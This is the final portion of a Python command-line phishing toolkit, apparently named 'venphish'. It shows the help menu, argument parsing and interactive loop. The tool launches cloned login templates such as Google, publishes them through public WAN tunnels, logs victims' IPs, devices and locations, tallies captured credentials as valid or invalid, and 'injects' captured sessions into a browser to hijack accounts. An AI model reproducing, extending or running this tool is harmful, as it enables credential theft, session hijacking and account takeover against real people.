    print(f"    {DIM_WHT}  WAN mode          {RST}{(NEON_GRN+G_OK) if cf_ok else (NEON_AMBER+'auto-install on launch')}{RST}")
    print(f"    {DIM_WHT}  session inject    {RST}{(NEON_GRN+G_OK) if (ff_ok or ch_ok) else (NEON_AMBER+'install Firefox/Chrome')}{RST}")
    print()


def _print_help():
    w = ui_width()
    print()
    print(section("COMMANDS", w, NEON_CYN))
    groups = [
        ("run", [
            ("Enter",          "run picker + launch again"),
            ("launch <tpl>",   "launch a template directly"),
            ("list / ls",      "list templates"),
        ]),
        ("loot", [
            ("sessions",       "list captured sessions"),
            ("inject <id>",    "open browser with captured session"),
            ("autoinject <m>", "ask | always | never on capture"),
            ("visits [n]",     "visitor IPs / devices / geo"),
            ("stats",          "capture statistics"),
        ]),
        ("system", [
            ("doctor",         "check environment"),
            ("deps / install", "install deps + portable browser"),
            ("clear",          "clear screen"),
            ("help",           "this menu"),
            ("quit / q",       "exit"),
        ]),
    ]
    for title, rows in groups:
        print(f"\n    {NEON_PUR}{BLD}{title}{RST}")
        for c, d in rows:
            print(f"      {NEON_CYN}{c:<17}{RST}{DIM_WHT}{d}{RST}")
    print()


def cmd_visits(limit=25):
    with _lock:
        rows = list(_visits[-limit:])
        total = _visit_cnt
    if not rows:
        print(f"\n  {DIM_GRY}no visits logged yet.{RST}\n")
        return
    w = ui_width()
    loc_w = max(8, w - 58)
    print()
    print(section("VISITORS", w, NEON_CYN))
    print(f"    {DIM_GRY}showing {len(rows)} of {total}  {G_DOT}  {VISITS_FILE.name}{RST}")
    print()
    for v in rows:
        g = v.get("geo") or {}
        loc = ", ".join(x for x in (g.get("city"), g.get("country_code")) if x) \
              or "-"
        mark = f" {NEON_AMBER}{G_WARN}{RST}" if (g.get("proxy") or g.get("hosting")) else ""
        print(f"    {NEON_MAG}{BLD}[{v.get('n', 0):>3}]{RST}  "
              f"{NEON_YEL}{str(v.get('ip','?')):<16}{RST}  "
              f"{NEON_CYN}{str(v.get('device','?'))[:22]:<22}{RST}  "
              f"{DIM_WHT}{loc[:loc_w]:<{loc_w}}{RST}  "
              f"{DIM_GRY}{str(v.get('time',''))[11:19]}{RST}{mark}")
    print()


def _show_stats():
    with _lock:
        total, v, iv, se = _cap_count, _valid_cnt, _invalid_cnt, _session_cnt
        vis = _visit_cnt
    unver = total - v - iv
    w = ui_width()
    print()
    print(section("STATISTICS", w, NEON_CYN))
    print()

    def stat(label, value, col, bar_of=0):
        line = f"    {DIM_WHT}{label:<16}{RST}{col}{BLD}{value:>7}{RST}"
        if bar_of:
            line += f"   {progress_bar(value, bar_of, 20)}"
        print(line)

    stat("page visits", vis, NEON_YEL)
    stat("captures",    total, NEON_CYN, vis)
    print(f"    {DIM_GRY}{G_H * 16}{RST}")
    stat("valid",       v,     NEON_GRN, total)
    stat("invalid",     iv,    NEON_RED, total)
    stat("other",       unver, NEON_AMBER, total)
    stat("sessions",    se,    NEON_PUR, total)
    print()


def _startup_env_warn():
    warnings = []
    if not find_firefox() and not find_chrome():
        warnings.append("no Firefox or Chrome found, session inject disabled (run 'doctor' for details)")
    if not get_cloudflared_path():
        warnings.append("cloudflared not found, will auto-download on first WAN launch")
    for w in warnings:
        warn(w)
    if warnings:
        print()


def main():
    port = DEFAULT_PORT
    args = sys.argv[1:]
    i = 0
    doctor_only = False
    tpl_arg = "google"
    mode_arg = None
    auto_yes = False
    while i < len(args):
        a = args[i]
        if a in ("-p", "--port"):
            if i + 1 >= len(args):
                print(f"error: {a} requires a port number", file=sys.stderr)
                return 2
            raw = args[i + 1]
            try:
                port = int(raw)
            except ValueError:
                print(f"error: invalid port {raw!r}, expected an integer 1-65535",
                      file=sys.stderr)
                return 2
            if not 1 <= port <= 65535:
                print(f"error: port {port} out of range, expected 1-65535",
                      file=sys.stderr)
                return 2
            i += 2
        elif a in ("-t", "--template"):
            if i + 1 >= len(args):
                print(f"error: {a} requires a template name", file=sys.stderr)
                return 2
            tpl_arg = args[i + 1].strip().lower()
            i += 2
        elif a in ("-m", "--mode"):
            if i + 1 >= len(args):
                print(f"error: {a} requires a mode (localhost/lan/wan)", file=sys.stderr)
                return 2
            mode_arg = args[i + 1].strip().lower()
            i += 2
        elif a in ("-y", "--yes"):
            auto_yes = True
            i += 1
        elif a in ("-h", "--help"):
            print("Usage: venphish.py [--port PORT] [--template TPL] [--mode localhost|lan|wan] [--yes] [--doctor]")
            return
        elif a in ("--doctor", "-d"):
            doctor_only = True
            i += 1
        else:
            i += 1

    load_sessions()
    load_visits()
    load_stats()
    banner()

    if doctor_only:
        cmd_doctor()
        return

    _startup_env_warn()

    if tpl_arg not in available_templates():
        err(f"template '{tpl_arg}' not found in {TEMPLATE_ROOT}")
        return
    tpl = tpl_arg

    if mode_arg:
        if mode_arg not in ("localhost", "lan", "wan"):
            err(f"invalid mode '{mode_arg}', use localhost, lan, or wan")
            return
        mode = mode_arg
    else:
        mode = mode_picker()
        if not mode:
            return

    if mode == "wan" and not auto_yes and not mode_arg:
        print(); warn("WAN mode creates a PUBLIC link reachable from anywhere.")
        if prompt("type 'y' to proceed:").lower() not in ("y", "yes"):
            err("cancelled."); return
    if mode == "lan" and not auto_yes and not mode_arg:
        print(); warn("LAN mode exposes this to every device on your network.")
        if prompt("type 'y' to proceed:").lower() not in ("y", "yes"):
            err("cancelled."); return

    print()
    spin("initializing server", 0.6)
    spin(f"loading template: {tpl}", 0.5)
    if mode == "wan":
        spin("provisioning tunnel", 0.4)

    launch(tpl, mode, port)

    while True:
        try:
            sys.stdout.write(f"\n  {NEON_MAG}{BLD}venphish{RST}{NEON_CYN}{G_ARROW}{RST} ")
            sys.stdout.flush()
            line = input().strip()
        except (EOFError, KeyboardInterrupt): break

        if not line:
            tpl = template_picker()
            if not tpl: continue
            mode = mode_picker()
            if not mode: continue
            launch(tpl, mode, port)
            continue

        parts = line.split()
        cmd = parts[0].lower()

        if cmd in ("quit", "exit", "q"): break
        elif cmd in ("help", "h", "?"): _print_help()
        elif cmd == "stats":    _show_stats()
        elif cmd == "sessions": cmd_sessions()
        elif cmd in ("autoinject", "ai"):
            global AUTO_INJECT
            if len(parts) > 1 and parts[1].lower() in ("ask", "always", "never"):
                AUTO_INJECT = parts[1].lower()
                ok(f"auto-inject = {AUTO_INJECT}")
            else:
                info(f"auto-inject = {AUTO_INJECT}   (usage: autoinject ask|always|never)")
        elif cmd in ("visits", "ips"):
            try:
                cmd_visits(int(parts[1]) if len(parts) > 1 else 25)
            except ValueError:
                cmd_visits()
        elif cmd == "doctor":   cmd_doctor()
        elif cmd in ("deps", "install"):
            if len(parts) > 1 and parts[1].lower() in ("portable", "browser", "chromium"):
                ensure_portable_browser()
            else:
                cmd_deps()
        elif cmd == "inject":
            if len(parts) < 2: err("usage: inject <capture_id>"); continue
            try: cmd_inject(int(parts[1]))
            except ValueError: err("invalid capture id")
        elif cmd == "clear":
            os.system("cls" if os.name == "nt" else "clear"); banner()
        elif cmd in ("list", "ls"):
            tpls = available_templates(); print()
            for i, k in enumerate(tpls, 1):
                meta = TEMPLATES[k]
                tags = []
                if meta.get("auth"): tags.append(f"{NEON_GRN}validator{RST}")
                if meta.get("inject") == "browser": tags.append(f"{NEON_PUR}browser-inject{RST}")
                if meta.get("inject") == "oauth":   tags.append(f"{NEON_CYN}oauth{RST}")
                tag_str = ("  ·  " + "  ".join(tags)) if tags else ""
                print(f"    {NEON_RED}[{i:02d}]{RST}  {NEON_CYN}{meta['display']:<12}{RST}  {DIM_WHT}{meta['desc']}{RST}{tag_str}")
            print()
        elif cmd == "launch":
            if len(parts) < 2: err("usage: launch <template-name>"); continue
            name = parts[1].lower()
            if name not in available_templates():
                err(f"unknown template '{name}'"); continue
            mode = mode_picker()
            if not mode: continue
            launch(name, mode, port)
        else:
            print(f"  {DIM_GRY}unknown command. type 'help'.{RST}")

    print(f"\n  {DIM_GRY}session closed.{RST}\n")


if __name__ == "__main__":
    sys.exit(main() or 0)
